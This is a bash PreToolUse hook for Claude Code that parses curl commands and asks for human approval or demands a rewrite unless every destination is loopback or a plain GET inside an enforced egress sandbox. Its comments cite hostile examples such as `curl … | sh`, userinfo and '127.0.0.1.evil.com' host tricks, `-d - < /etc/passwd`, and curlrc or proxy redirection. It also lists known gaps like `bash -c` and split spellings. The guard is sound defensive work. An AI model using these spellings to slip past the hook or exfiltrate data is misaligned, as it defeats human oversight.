#!/usr/bin/env bash
# PreToolUse hook: curl の宛先がループバックだけだと示せないときに ask を返す。
#
# `Bash(curl:*)` は permissions.ask に置かない。Claude Code 2.1.285 では ask ルールに一致した
# 呼び出しにフックの allow が効かず、ループバック宛だけ緩める向きが作れないため
# (ADR 0008 / 0009)。代わりにこのフックが、ワンショットのダウンロードや `curl … | sh` に
# 人間の承認を挟む。日常の `curl http://localhost:3000/api` は無出力で classifier に任せる。
#
# `permissions` はこの区別を表現できない: ルールはプレフィックス照合で、URL はフラグの後ろ
# (`curl -sS -H … URL`)に来るので `Bash(curl http://localhost:*)` では届かない。
# そこで git-push-guard.sh と同じくコマンド文字列全体を読む。
#
# egress の境界(nono のプロキシか、Claude Code の Bash サンドボックスのプロキシ)が強制されているときは、
# ループバック以外の宛先でも、http(s) への GET だけを送る curl は止めない。宛先のホストは境界が縛り、
# 本文・認証・メソッド・プロキシを変える flag が無いことをこのフックが読む(ADR 0026。境界の判定は egress_enforced)。
#
# Decision contract (docs: PreToolUse hookSpecificOutput):
#   ask         — curl を実行しうる token があり、宛先がループバックだけだと示せず、egress の境界の内側で
#                 送る GET だとも示せないとき(読み切れない綴り・curlrc・未知の flag やパイプ先・
#                 境界が無いときのループバック以外の宛先)、
#                 または reader が 1 token に飲み込んだ curl が字面の床に一致したとき
#   deny        — 書き直しを求める deny が 2 つある(理由の文が「書き直しを求めます」で始まる)。
#                 (1) curl がコマンドの語の segment に、変数かコマンド置換(reader の expansion の印)があるとき。
#                 URL とパスをリテラルで書く形への書き直しを求める(承認しても値が見えないため。VARIABLE_TOKEN)。
#                 (2) ask の理由が最初の heredoc 演算子より後ろ(本文の行か、本文の後ろのコマンド)にだけあるとき。
#                 本文をファイルに書く形への書き直しを求める(承認しても本文と実際のコマンドを読み分けられないため)
#                 判定の強さは (1) > ask > (2)。deny は承認では通らないので、書き直したコマンドがもう一度このフックを通る
#   (no output) — curl を実行しうる token が無く字面の床にも一致しないか、すべての segment が
#                 ループバック宛だけの curl か、境界の内側で GET だけを送る curl か、
#                 INERT_COMMANDS(`echo curl`・`grep -rn curl …` も含む)。classifier が判定する
#   このフックは allow を返さない。
#
# フックが死ぬ(未配置・クラッシュ)と curl は classifier の判定だけになる(git-push-guard と同じ向き)。
# 8192 byte を超えるコマンドは安く読めないので、行単位の字面の床だけを当てる(ADR 0009)。
# 残存(ADR 0009): `bash -c "curl …"` の内側、`cu""rl …` や `/usr/bin/cur?`(下の `*curl*` の
# 早期終了が reader の引用符除去と展開より先に走る)、`c=curl; $c …`(curl と読める token が無い)。
#
# 認識は全階層(flag・パイプ先・URL スキーム・ホスト)が許可リスト。未知の token は
# 「たぶん安全」ではなく ask にする。
#
# 残存(受容): 縛るのは宛先アドレスだけで、最終到達先(ループバックのリスナーによる中継)と
# 副作用(`-o` / `--dump-header` / `>`)は縛らない。新たな到達性が増えない理由は .claude/rules/curl-localhost-guard.md。
#
# 引用符の外の `?` / `[` も `*` と同じく語の数を変えるので拒否する。ただし token 自身がループバック URL で、
# authority に glob が無いものは通す(glob_token_is_loopback_safe。理由は .claude/rules/curl-localhost-guard.md)。
# glob は宛先チェックそのものを破るので、上の残存とは違って受容しない。
# classify_segment とその呼び先は shell_reader_each_segment が名前で間接的に呼ぶ。
# 新しい shellcheck は SC2329、CI の ubuntu に入っている古い版は同じ指摘を SC2317 で出すので両方を抑制する。
# shellcheck disable=SC2317,SC2329
set -euo pipefail

# 起動の自前の部分。起動 module(lib/command-guard.bash)が無い・壊れているときも ask を返すため、各 guard が持つ。
# 手順と理由は module のヘッダ。動詞を含まない入力は module を読まずに終わる。
COMMAND_GUARD_STDIN_FAILED=0
COMMAND_GUARD_STDIN=$(cat) || COMMAND_GUARD_STDIN_FAILED=1
# 動詞は自前の部分の照合と command_guard_start の --verb で共有する(ずれると動詞を含む入力が module に届かない)。
COMMAND_GUARD_VERB='*curl*'
# JSON は文字を \uXXXX でも書けるので、`\u` を含む入力も module に渡す(module が jq で取り出す COMMAND の照合より狭くしない)。
# shellcheck disable=SC2053 # 動詞は glob として照合する
[[ $COMMAND_GUARD_STDIN_FAILED -eq 1 || "$COMMAND_GUARD_STDIN" == $COMMAND_GUARD_VERB ||
    "$COMMAND_GUARD_STDIN" == *\\u* ]] || exit 0
command_guard_dir=${BASH_SOURCE[0]%/*}
[[ "$command_guard_dir" != "${BASH_SOURCE[0]}" ]] || command_guard_dir=.
# shellcheck source-path=SCRIPTDIR source=lib/command-guard.bash
if [[ ! -r "$command_guard_dir/lib/command-guard.bash" ]] || ! "$BASH" -n "$command_guard_dir/lib/command-guard.bash" ||
    ! source "$command_guard_dir/lib/command-guard.bash" || ! declare -F command_guard_start command_guard_emit >/dev/null; then
    printf '%s\n' '{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"ask","permissionDecisionReason":"curl-localhost-guard: フックの部品を読めないため承認が必要です(起動 module を読めない)"}}'
    exit 0
fi

# 引用符を解釈して token に分ける reader は他のフックと共有している。読めなかった理由は flag で返るだけで、
# 扱いは segment の走査(classify_segment)の前の判定で決める。
command_guard_start --name curl-localhost-guard --verb "$COMMAND_GUARD_VERB" --on-unreadable ask \
    --lib shell-reader.bash \
    --require 'shell_reader_read shell_reader_each_segment shell_reader_token_has_mark shell_reader_segment_follows shell_reader_text_floor_matches'
# command_guard_start から戻った時点で、COMMAND(.tool_input.command。動詞に一致する)と jq が使える。

ASK_REASON='curl-localhost-guard: 宛先がループバック(localhost / 127.0.0.0/8 / [::1])だけだとも、egress の境界の内側で送る GET だけだとも確認できないため、承認が必要です。無人の実行(claude -p)では承認する人がいないため、この確認は拒否として返り、この curl は実行されません。'
# shellcheck disable=SC2016 # 理由の文のバッククォートは文字
VARIABLE_REASON_TAIL='フックは宛先と flag を読み切れず、承認する人にも値が見えません。URL と出力先のパスをリテラルで書いた curl を実行してください。値を調べる必要があるときは、先にその値を出すコマンドを 1 回の呼び出しで実行し、次の呼び出しで結果をリテラルで書きます。複数の URL を取るときは、ループや変数ではなく curl をリテラルで並べます。トークンなどの認証情報は表示させず、別の呼び出しでヘッダをファイルに書き出して `-H @<file>` で渡します(この形は承認が要ります)。'
# shellcheck disable=SC2016 # 理由の文のバッククォートは文字
HEREDOC_REASON='curl-localhost-guard: 書き直しを求めます(このコマンドを禁じる方針ではありません)。確認が要る理由が heredoc(`<<`)の本文か、その後ろにだけあります。このフックは heredoc の本文がどこで終わるかを読めないので、本文を Write ツールでファイルに書き、そのファイルを渡す形にしてください(`python3 <file>`、`git commit -F <file>`、`gh pr create --body-file <file>`)。heredoc の後ろに続けていたコマンドは別の呼び出しにします。'

# curl は引数を見る前に curlrc を読み、`proxy = …` の 1 行でループバック URL が任意のホストへ
# 振り替わる。`--resolve` / `--connect-to` / `-x` を綴りで落としても、コマンド文字列に痕跡を
# 残さないファイル 1 つで無効になるため、存在自体を「読み切れない」として扱う。
# ここでは記録だけして、判定は curl を実行しうる token があるか確かめた後(末尾)で行う。
# curl は次のうち最初に存在するものを読む。XDG_CONFIG_HOME が無いときは `$CURL_HOME/.config/curlrc` と
# `$HOME/.config/curlrc` も読む(curl 8.7.1 で実測)。順序は問わず、どれか 1 つでもあれば扱いは同じ。
# このリポジトリは curlrc を管理していない。
# (環境変数の `http_proxy` も同じクラスだが、フックの環境は Bash ツールの環境と別なので検査不能。)
CURLRC_PRESENT=0
for rc in "${CURL_HOME:-}/.curlrc" "${XDG_CONFIG_HOME:-}/curlrc" "${HOME:-}/.curlrc" \
    "${CURL_HOME:-}/.config/curlrc" "${HOME:-}/.config/curlrc"; do
    case "$rc" in /.curlrc | /curlrc | /.config/curlrc) continue ;; esac
    if [[ -e "$rc" || -L "$rc" ]]; then
        CURLRC_PRESENT=1
        break
    fi
done

# segment の token の印を引く。classify_segment_tokens は先頭のシェルのキーワードを外した token を各関数に渡すので、
# 外した数(MARK_OFFSET)を足して reader の segment の中の位置に戻す。ほかの走査では 0。
MARK_OFFSET=0
token_has_mark() {
    local index=$1
    shift
    shell_reader_token_has_mark "$((MARK_OFFSET + index))" "$@"
}

# --- host classification -----------------------------------------------------

# True when the bare host (no scheme, no port, no path) is loopback.
is_loopback_host() {
    case "$1" in
    localhost | ::1 | '[::1]') return 0 ;;
    # 127.0.0.0/8. The octet shape is checked so `127.0.0.1.evil.com` — a real
    # registrable name that merely starts with the digits — is not loopback.
    127.*)
        local rest=${1#127.}
        [[ "$rest" =~ ^[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}$ ]] && return 0
        return 1
        ;;
    esac
    return 1
}

# True when a URL-ish token addresses loopback and nothing else.
is_loopback_url() {
    local url=$1 authority host

    # Brace and bracket globbing turns one token into many URLs, and only the
    # `[::1]` authority form is worth reading through.
    case "$url" in
    *'{'* | *'}'*) return 1 ;;
    esac

    # Scheme: absent (curl assumes http) or http/https. Anything else — file://,
    # dict://, gopher://, scp://, telnet:// — is a different capability.
    case "$url" in
    http://*) url=${url#http://} ;;
    https://*) url=${url#https://} ;;
    *://*) return 1 ;;
    esac

    # Authority runs up to the first path, query or fragment delimiter.
    authority=${url%%/*}
    authority=${authority%%\?*}
    authority=${authority%%#*}
    [[ -z "$authority" ]] && return 1

    # Userinfo is the trap: in `http://localhost@evil.com/` the host is
    # evil.com. Rather than parse it, refuse the form outright.
    case "$authority" in
    *@*) return 1 ;;
    esac

    # Port. The bracketed IPv6 form keeps its brackets so is_loopback_host can
    # match `[::1]` exactly.
    case "$authority" in
    \[*\]) host=$authority ;;
    \[*\]:*) host=${authority%%\]:*}] ;;
    *:*) host=${authority%%:*} ;;
    *) host=$authority ;;
    esac

    is_loopback_host "$host"
}

# True when a token carrying an unquoted `?` or `[` can still be read. The one
# safe shape is a loopback URL whose authority is entirely literal: pathname
# expansion can only replace the glob, so every word it can produce still begins
# with the same `http://localhost:3000/` and still addresses loopback. A glob
# anywhere in the authority is refused — `http://localhost?x` reads as host
# `localhost` here while the shell can expand it to `localhostsomething` — and a
# token that is not a URL at all (`[ab]evil.example` as a `-H` value) is refused
# outright, because the extra words it produces become curl's next arguments.
glob_token_is_loopback_safe() {
    # `--url=…` is the one flag whose value is itself the URL, so the prefix is
    # stripped rather than making that spelling a prompt.
    local token=${1#--url=} authority

    is_loopback_url "$token" || return 1

    case "$token" in
    http://*) authority=${token#http://} ;;
    https://*) authority=${token#https://} ;;
    *) authority=$token ;;
    esac
    # Up to the first `/` only — `?` and `#` are NOT cut here, because a `?` in
    # that position is the glob this function exists to refuse, not a query
    # delimiter the shell knows about.
    authority=${authority%%/*}
    # `[::1]` is the only bracketed authority is_loopback_host accepts, and its
    # bracket expression can match nothing but `:` or `1`.
    authority=${authority#'[::1]'}
    case "$authority" in
    *'?'* | *'['* | *']'* | *'*'*) return 1 ;;
    esac
    return 0
}

# --- curl segment classification ---------------------------------------------

# Flags that take no value. Short flags may be bundled (`-fsSL`), so the bundle
# is checked letter by letter against SAFE_SHORT_FLAGS.
# `--location-trusted` is deliberately absent: it forwards the credentials to
# wherever the redirect points. `--disable` is absent as well — it suppresses the
# curlrc, but the hook already bails when a curlrc exists, and listing it here
# would read as if spelling it were the defence.
SAFE_LONG_FLAGS='--silent --show-error --verbose --include --head --insecure --fail --fail-with-body --fail-early --globoff --compressed --no-buffer --ipv4 --ipv6 --progress-bar --no-progress-meter --http1.1 --http2 --path-as-is --raw --tcp-nodelay --no-keepalive --remote-name --create-dirs --get'
SAFE_SHORT_FLAGS='sSvIikfgN46O#'

# `-L` / `--location` は egress の境界の内側でだけ通す(classify_curl はこれを見たら境界を求める)。
# ループバックのリスナーが 3xx を返せば curl 自身がリダイレクト先へ接続するので、境界が無ければ
# 「宛先がすべてループバック」という検査を正面から破る。境界があれば、リダイレクト先も境界が縛る。
REMOTE_ONLY_LONG_FLAGS='--location'
REMOTE_ONLY_SHORT_FLAGS='L'

# Flags whose value is the next token and is not a URL.
SAFE_VALUE_LONG_FLAGS='--request --header --data --data-raw --data-binary --data-urlencode --json --output --write-out --max-time --connect-timeout --retry --retry-delay --retry-max-time --user-agent --referer --cookie --cookie-jar --range --max-filesize --dump-header --form-string --oauth2-bearer --user --aws-sigv4 --http-version'
SAFE_VALUE_SHORT_FLAGS='XHdomwAebcr'

# ループバック以外の宛先を GET だけと読むときに、上の許可リストからさらに外す flag(ADR 0026)。
# 本文(--data* / --json / --form* / --upload-file)、認証(--user / --cookie / --oauth2-bearer / --aws-sigv4)、
# ヘッダ、メソッド、宛先の振り替え(--proxy / --resolve / --connect-to / --unix-socket / --config / --next)、
# クエリの追加を運ぶ flag。curl は長オプションの省略形を受け付けないので、名前の前方一致で族ごと外す。
# 前方一致なので `--user-agent` と `--cookie-jar` も外れる。短い綴りは長い名前で照合するので、
# 同じ flag の `-A` / `-c` も外す(長い綴りと短い綴りで判定を変えない)。
# 許可リストに無い flag(`--netrc` / `--variable` / `--socks5` / `--cert` など)は、この一覧に関係なく ask になる。
REMOTE_DISQUALIFYING_LONG_PREFIXES='--data --form --upload-file --user --cookie --header --request --oauth2-bearer --json --proxy --config --aws-sigv4 --url-query --next --resolve --connect-to --unix-socket'
REMOTE_DISQUALIFYING_SHORT_FLAGS='dFTubHXxKAc'

in_list() {
    local needle=$1 list=$2 item
    for item in $list; do
        [[ "$item" == "$needle" ]] && return 0
    done
    return 1
}

# $1 = flag(`-d` / `--data` の形), $2 = その値。値がローカルのファイルか標準入力を本文などに
# 読み込む形なら 0。`@file` はファイルを、`-` は標準入力を読む。ただし `-o` / `--output` の `-` は
# 標準出力への書き出しなので読み込みではない。`--data-urlencode` は `name@file` の形でもファイルを読む。
value_reads_local_input() {
    case "$2" in
    @*) return 0 ;;
    -)
        [[ "$1" == -o || "$1" == --output ]] && return 1
        return 0
        ;;
    esac
    [[ "$1" == --data-urlencode && "$2" == *@* ]] && return 0
    return 1
}

# 長い名前の flag(`--flag`、`=` より前)が REMOTE_DISQUALIFYING_LONG_PREFIXES のどれかで始まれば 0。
remote_disqualifies_long() {
    local prefix
    for prefix in $REMOTE_DISQUALIFYING_LONG_PREFIXES; do
        [[ "$1" == "$prefix"* ]] && return 0
    done
    return 1
}

# Every token of a bundled short flag must be a known no-value short flag; a
# bundle whose LAST letter takes a value (`-sSo out.json`) is also accepted.
# 途中の文字が値を取る flag なら、残りがその値になる(curl と同じ読み。`-XPOST`、`-sSHAccept: x`)。
# flag として読んだ文字(値の部分を除く)を SHORT_BUNDLE_LETTERS に残す。classify_curl が境界の要否と
# GET だけかを文字ごとに見るため。
# Returns 0 = no value consumed, 1 = value token consumed, 2 = unrecognized.
SHORT_BUNDLE_LETTERS=''
classify_short_bundle() {
    local bundle=${1#-} index letter last no_value=$SAFE_SHORT_FLAGS$REMOTE_ONLY_SHORT_FLAGS
    SHORT_BUNDLE_LETTERS=''
    [[ -z "$bundle" ]] && return 2
    last=${bundle: -1}
    for ((index = 0; index < ${#bundle} - 1; index++)); do
        letter=${bundle:index:1}
        SHORT_BUNDLE_LETTERS+=$letter
        [[ "$no_value" == *"$letter"* ]] && continue
        if [[ "$SAFE_VALUE_SHORT_FLAGS" == *"$letter"* ]]; then
            value_reads_local_input "-$letter" "${bundle:index+1}" && return 2
            return 0
        fi
        return 2
    done
    SHORT_BUNDLE_LETTERS+=$last
    if [[ "$no_value" == *"$last"* ]]; then
        return 0
    elif [[ "$SAFE_VALUE_SHORT_FLAGS" == *"$last"* ]]; then
        return 1
    fi
    return 2
}

# --- egress の境界 -----------------------------------------------------------

# ループバック以外の宛先に GET を送る curl を無出力にしてよいか(ADR 0026)。宛先のホストを縛るのは
# egress の境界で、このフックは境界が強制されていることだけを確かめる:
# - nono の内側(INSIDE_NONO_SANDBOX が空でない)。nono のプロキシが allow_domain の外への接続を拒む。
# - Claude Code の Bash サンドボックスが有効(~/.claude/settings.json の sandbox.enabled が true)で、
#   この呼び出しが dangerouslyDisableSandbox: true を付けていない。サンドボックスのプロキシが
#   allowedDomains の外への接続を止める。
# どちらかを読めない(設定ファイルが無い・JSON でない、stdin の値が真偽値でない)ときは境界が無いとみなす。
# project / local / managed の設定と CLI の --settings が sandbox.enabled を上書きする経路は読まない(ADR 0026 の残存)。
# jq を 2 回起動するので、ループバック以外の宛先を見たときにだけ 1 回評価して EGRESS_ENFORCED に残す。
EGRESS_ENFORCED=''
egress_enforced() {
    if [[ -z "$EGRESS_ENFORCED" ]]; then
        EGRESS_ENFORCED=0
        if [[ -n "${INSIDE_NONO_SANDBOX:-}" ]]; then
            EGRESS_ENFORCED=1
        elif [[ -n "${HOME:-}" && -f "$HOME/.claude/settings.json" ]] &&
            [[ "$(jq -r '.sandbox.enabled == true' "$HOME/.claude/settings.json" 2>/dev/null)" == true ]] &&
            [[ "$(printf '%s' "$COMMAND_GUARD_STDIN" | jq -r '.tool_input.dangerouslyDisableSandbox // false | tostring' 2>/dev/null)" == false ]]; then
            EGRESS_ENFORCED=1
        fi
    fi
    [[ $EGRESS_ENFORCED -eq 1 ]]
}

# http / https の scheme を明示した、ホストを問わない URL か。境界の内側の GET として読める形だけを通す。
# scheme の省略は拒む: curl は `ftp.` / `dict.` / `ldap.` などで始まるホストに別のプロトコルを推測する。
# userinfo(`https://user:pw@host/`)は認証を運ぶ。ブレースとブラケットは curl 自身の URL glob で、
# 1 つの URL が多数のリクエストになる(ループバックの `[::1]` の形は is_loopback_url が先に受け持つ)。
# 空白と制御文字は URL の一部ではない。
is_plain_web_url() {
    local url=$1 authority
    case "$url" in
    *'{'* | *'}'* | *'['* | *']'* | *[[:space:][:cntrl:]]*) return 1 ;;
    http://*) url=${url#http://} ;;
    https://*) url=${url#https://} ;;
    *) return 1 ;;
    esac
    authority=${url%%/*}
    authority=${authority%%\?*}
    authority=${authority%%#*}
    [[ -n "$authority" ]] || return 1
    case "$authority" in *@*) return 1 ;; esac
    return 0
}

# $@ = the tokens of one segment, starting at the `curl` binary.
# Returns 0 when every flag is recognized and every target is loopback, or when
# egress is enforced and the request is a GET (ADR 0026):
# ループバック以外の http(s) の宛先か `-L` を見たら remote を立て、REMOTE_DISQUALIFYING_* の flag を見たら
# get_only を下ろす。remote が立ったら、境界が強制されていて get_only のままのときだけ 0。
classify_curl() {
    local tokens=("$@")
    # 関数を token ごとに呼ぶので、位置引数を空にする(shell_reader_each_segment のコメントを参照)。
    set --
    local count=${#tokens[@]}
    local index=1 token value urls=0 rc remote=0 get_only=1 letters

    # 情報を出すだけの綴りは、ほかに引数が無ければ通信しない(`curl --version | head -1`)。
    if [[ $count -eq 2 ]]; then
        case "${tokens[1]}" in --version | -V | --help | -h | --manual | -M) return 0 ;; esac
    fi

    while [[ $index -lt $count ]]; do
        token=${tokens[$index]}

        # Input redirection feeds a local file into the request body, which is
        # the same capability `-d @file` is refused for below. Refusing it here
        # keeps that rule from being a formality `-d - < /etc/passwd` walks past.
        # Matched on the operator SHAPE (optional file descriptor, then `<`)
        # rather than on `<` anywhere in the token: the reader (lib/shell-reader.bash) has already
        # split every real redirection into its own token, so a `<` left inside
        # a token can only have come from quotes, and refusing those made
        # `curl --data='<ping/>' http://localhost/` prompt for nothing.
        if [[ "$token" =~ ^[0-9]*\< ]]; then
            return 1
        fi

        # Output redirections are not curl's arguments. The reader (lib/shell-reader.bash) kept any
        # file-descriptor digit attached to the operator, so a bare operator
        # consumes the filename that follows and an operator with the filename
        # already glued on consumes only itself.
        # 読み飛ばすのは reader が演算子として読んだ token だけ(印の operator)。
        # 引用された `">"` や `\>` は curl の引数で、字面で判定すると次の引数(2 つ目の URL)まで
        # 読み飛ばしてしまう(`curl http://localhost/ ">" https://evil.example/` が無出力になっていた)。
        # classify_segment は segment の先頭から渡すので、index は segment の中の位置のまま引ける。
        if token_has_mark "$index" operator; then
            if [[ "$token" =~ ^[0-9]*\>[\>|]?$ ]]; then
                index=$((index + 2))
                continue
            elif [[ "$token" =~ ^[0-9]*\>[\>|]?. ]]; then
                index=$((index + 1))
                continue
            fi
        fi

        case "$token" in
        --url)
            value=${tokens[$((index + 1))]:-}
            [[ -z "$value" ]] && return 1
            if ! is_loopback_url "$value"; then
                is_plain_web_url "$value" || return 1
                remote=1
            fi
            urls=$((urls + 1))
            index=$((index + 2))
            ;;
        --url=*)
            if ! is_loopback_url "${token#--url=}"; then
                is_plain_web_url "${token#--url=}" || return 1
                remote=1
            fi
            urls=$((urls + 1))
            index=$((index + 1))
            ;;
        --*=*)
            in_list "${token%%=*}" "$SAFE_VALUE_LONG_FLAGS" || return 1
            # `-d @file` / `--data=@file` reads a local file into the body.
            value_reads_local_input "${token%%=*}" "${token#*=}" && return 1
            remote_disqualifies_long "${token%%=*}" && get_only=0
            index=$((index + 1))
            ;;
        --*)
            if in_list "$token" "$SAFE_LONG_FLAGS"; then
                index=$((index + 1))
            elif in_list "$token" "$REMOTE_ONLY_LONG_FLAGS"; then
                remote=1
                index=$((index + 1))
            elif in_list "$token" "$SAFE_VALUE_LONG_FLAGS"; then
                value=${tokens[$((index + 1))]:-}
                [[ -z "$value" ]] && return 1
                value_reads_local_input "$token" "$value" && return 1
                remote_disqualifies_long "$token" && get_only=0
                index=$((index + 2))
            else
                # --proxy, --resolve, --connect-to, --next, --config,
                # --unix-socket, --upload-file, --form … each of which can put
                # the request somewhere other than the URL says.
                return 1
            fi
            ;;
        -)
            return 1
            ;;
        -*)
            set +e
            classify_short_bundle "$token"
            rc=$?
            set -e
            letters=$SHORT_BUNDLE_LETTERS
            [[ "$letters" == *["$REMOTE_ONLY_SHORT_FLAGS"]* ]] && remote=1
            [[ "$letters" == *["$REMOTE_DISQUALIFYING_SHORT_FLAGS"]* ]] && get_only=0
            case $rc in
            0) index=$((index + 1)) ;;
            1)
                value=${tokens[$((index + 1))]:-}
                [[ -z "$value" ]] && return 1
                value_reads_local_input "-${token: -1}" "$value" && return 1
                index=$((index + 2))
                ;;
            *) return 1 ;;
            esac
            ;;
        *)
            if ! is_loopback_url "$token"; then
                is_plain_web_url "$token" || return 1
                remote=1
            fi
            urls=$((urls + 1))
            index=$((index + 1))
            ;;
        esac
    done

    # URL が無い curl(`curl -s`、素の `curl`)は、宛先がループバックだと示せないので ask にする。
    [[ $urls -gt 0 ]] || return 1
    [[ $remote -eq 0 ]] && return 0
    [[ $get_only -eq 1 ]] && egress_enforced
}

# Commands allowed to sit beside curl in a pipeline or a compound command.
# 入れるのは、ほかのプログラムを起動する経路を持たず、curl の環境(proxy の変数・CURL_HOME・HOME・
# CA の束)を変えないコマンドだけ。`curl … | sh` を止めたまま、`curl … | jq .` や
# `mkdir -p dl && curl -o dl/x …` を止めないため。
# - テキストのフィルタ: jq head tail cat wc grep egrep fgrep uniq tr cut column rev
# - 出力と待機: echo true sleep。printf は `-v` で変数を書ける(`printf -v https_proxy …`)ので、
#   `-v` を含む形と glob の印がある形は inert として扱わない(printf_segment_is_inert)
# - cwd を変えるだけ: cd(curl は cwd の curlrc を読まない)
# - ファイルとパスを調べるだけ: ls stat date pwd basename dirname realpath
# - file: `-z` は gzip などの決まった伸張プログラムを中身に対して起動するが、引数で選んだプログラムは起動しない
# - mkdir: ディレクトリを作るだけ。curlrc の名前を綴る token は CURLRC の検査が ask にする
# docker は ps / inspect / logs をサブコマンドの位置に直接書いた形だけ(docker_segment_is_inert)。
# 入れないもの: `sort`(`--compress-program=PROG` が PROG を起動し、`curl … | sort --compress-program=sh` が
# `| sh` と同じになる。macOS の /usr/bin/sort で実測)、`rg`(`--pre` が任意のプログラムを起動する)、
# `sed` / `awk`(`e` / `system()`)、`man`(ページャを起動する)、`find`(`-exec`)、`xargs`、`export`。
# シェルのキーワード(`for` / `while` / `if` と `do` / `then` / `done` など)と変数の代入は segment の形として読む
# (classify_segment_tokens。代入できる名前は ASSIGNABLE_NAME_RE)。
INERT_COMMANDS='jq head tail cat wc grep egrep fgrep uniq tr cut column echo printf true rev cd sleep ls stat date pwd basename dirname realpath file mkdir'

# token の `$` がすべて `$NAME` / `${NAME}`(引用符の中の形)で、残りがパスの文字(英数字と `_ . / -`)だけなら 0。
# この形は reader が bash と同期を外しようがなく(入れ子の引用符も置換も無い)、値は呼び出し前の環境から来る。
# `$_` は直前のコマンドの最後の引数なので、同じコマンドの中で値を作れる(`echo u; … "$HOME/.c${_}rlrc"`)。外す。
# reader は `$'c'`(ANSI-C quoting)と `$"c"` を `$c` の token にするが、bash には文字 `c` なので、変数参照に見える
# token で curlrc の名前を綴れる(`> ~/.$'c'$'u'rlrc`)。コマンドにこの 2 つの綴りがあれば、どの token も通さない
# (PLAIN_VARIABLES_READABLE)。
PLAIN_VARIABLES_READABLE=1
case "$COMMAND" in *"\$'"* | *'$"'*) PLAIN_VARIABLES_READABLE=0 ;; esac
# 同じコマンドの中で値が入る名前(ASSIGNED_NAMES)を参照していれば REFERENCES_ASSIGNED を立てる(呼び出し側が 0 に戻す)。
# その値は呼び出し前の環境から来るという前提が崩れるので、参照してよい位置を呼び出し側が絞る(ASSIGNED_REFERENCE_COMMANDS)。
REFERENCES_ASSIGNED=0
token_is_plain_variable_reference() {
    local rest=$1 before name
    [[ $PLAIN_VARIABLES_READABLE -eq 1 ]] || return 1
    while [[ "$rest" =~ \$(\{[A-Za-z_][A-Za-z0-9_]*\}|[A-Za-z_][A-Za-z0-9_]*) ]]; do
        name=${BASH_REMATCH[1]#\{}
        name=${name%\}}
        [[ "$name" == _ ]] && return 1
        [[ "$ASSIGNED_NAMES" == *" $name "* ]] && REFERENCES_ASSIGNED=1
        before=$rest
        rest=${rest/"${BASH_REMATCH[0]}"/}
        # 縮まなければ読み違えている。回り続けるとフックの timeout(判定なし)になるので、読み切れないとして返す。
        [[ "$rest" != "$before" ]] || return 1
    done
    [[ "$rest" =~ ^[A-Za-z0-9_./-]*$ ]]
}

# $@ = printf の segment の token。`-v` で変数を書く形(`-v` も `-vNAME` も)と、glob の印で `-v` になりうる形は inert ではない。
printf_segment_is_inert() {
    local tokens=("$@") index
    set --
    for ((index = 1; index < ${#tokens[@]}; index++)); do
        [[ "${tokens[$index]}" == -v* ]] && return 1
        token_has_mark "$index" glob && return 1
    done
    return 0
}

# $@ = docker の segment の token。サブコマンドの位置(token 1)が ps / inspect / logs なら 0。
# サブコマンドより前のオプション(`-H` / `--context` / `--config`)は接続先や設定を変えるので認めない。
docker_segment_is_inert() {
    case "${2:-}" in ps | inspect | logs) return 0 ;; esac
    return 1
}

# --- シェルのキーワードと代入 ------------------------------------------------

# 同じコマンドの中で値を入れてよい変数の名前(代入と `for` の変数): 英字で始まる 2 文字以内の英数字。
# 代入は export しなくても、すでに環境にある名前(Bash サンドボックスが設定する HTTPS_PROXY など)なら子プロセスに
# 渡るので、値ではなく名前で縛る。curl・ローダ・名前解決・シェル・git が環境から読む変数(`*_proxy`・CURL_HOME・HOME・
# XDG_CONFIG_HOME・CURL_CA_BUNDLE・SSL_CERT_*・DYLD_*・LD_*・LOCALDOMAIN・PATH と zsh の path・IFS・CDPATH・ENV・
# PS4・GIT_*・PAGER)とシェルの特殊変数は、どれも 3 文字以上で、この形と重ならない(2 文字の TZ は時刻の表示だけを変える)。
# 名前を広げるなら、拒む名前の一覧ではなく、この形の許可を足す。
ASSIGNABLE_NAME_RE='^[A-Za-z][A-Za-z0-9]?$'
# 代入の token(`name=` / `name+=` / `name[…]=`)。名前は BASH_REMATCH[1]。
ASSIGNMENT_RE='^([A-Za-z_][A-Za-z0-9_]*)(\[[^]]*\])?\+?='
# 同じコマンドの中で値が入る名前を引数で参照してよいコマンド。値が option になっても、プログラムを起動せず、
# ファイルの中身も変数も書かないものだけ(`printf -v`、`uniq IN OUT`、redirect の対象は入れない)。
ASSIGNED_REFERENCE_COMMANDS='echo cd mkdir ls stat file cat head tail wc basename dirname realpath docker'

# shell_reader_each_segment の callback。同じコマンドの中で値が入る名前を ASSIGNED_NAMES に集める: 代入、`for` の変数、
# `cd` が書き換える PWD / OLDPWD。代入が参照より後ろにあっても(ループの次の回)同じなので、走査の前に全 segment から集める。
ASSIGNED_NAMES=' '
collect_assigned_names() {
    local tokens=("$@") index=0
    set --
    while [[ $index -lt ${#tokens[@]} ]] && is_leading_keyword "${tokens[$index]}"; do
        index=$((index + 1))
    done
    case "${tokens[$index]:-}" in
    for) ASSIGNED_NAMES+="${tokens[$((index + 1))]:-} " ;;
    cd | =cd) ASSIGNED_NAMES+='PWD OLDPWD ' ;;
    esac
    while [[ "${tokens[$index]:-}" =~ $ASSIGNMENT_RE ]]; do
        ASSIGNED_NAMES+="${BASH_REMATCH[1]} "
        index=$((index + 1))
    done
    return 0
}

# 代入の値か `for` の語($1)を読めるなら 0: `$` もバッククォートも無いか、素の変数参照だけ(token_is_plain_variable_reference)。
# 末尾の `$` 1 つは、引用符の外の `$(` を開いたもの(中身は reader が後ろの segment に分け、同じ許可リストで読む)として許す。
# 置換の出力が値になっても、名前は ASSIGNABLE_NAME_RE、参照は ASSIGNED_REFERENCE_COMMANDS に限るので、値は意味を持たない。
# 代入を前置きにしたコマンド(`x=$(…) curl …`)は、reader が `)` で segment を切るので curl が別の segment に見えるが、
# bash も curl を実行し、環境に足すのは同じ 2 文字以内の名前だけなので、読み方は変わらない。
value_is_readable() {
    local value=$1
    [[ "$value" == *[\$\`]* ]] || return 0
    value=${value%\$}
    [[ "$value" == *[\$\`]* ]] || return 0
    token_is_plain_variable_reference "$value"
}

# $@ = 代入だけの segment の token。すべてが ASSIGNABLE_NAME_RE の名前への代入で、値を読めれば 0。
assignment_segment_is_readable() {
    local token name
    for token in "$@"; do
        [[ "$token" =~ $ASSIGNMENT_RE ]] || return 1
        name=${BASH_REMATCH[1]}
        [[ "$name" =~ $ASSIGNABLE_NAME_RE && "$token" == "$name="* ]] || return 1
        value_is_readable "${token#*=}" || return 1
    done
    return 0
}

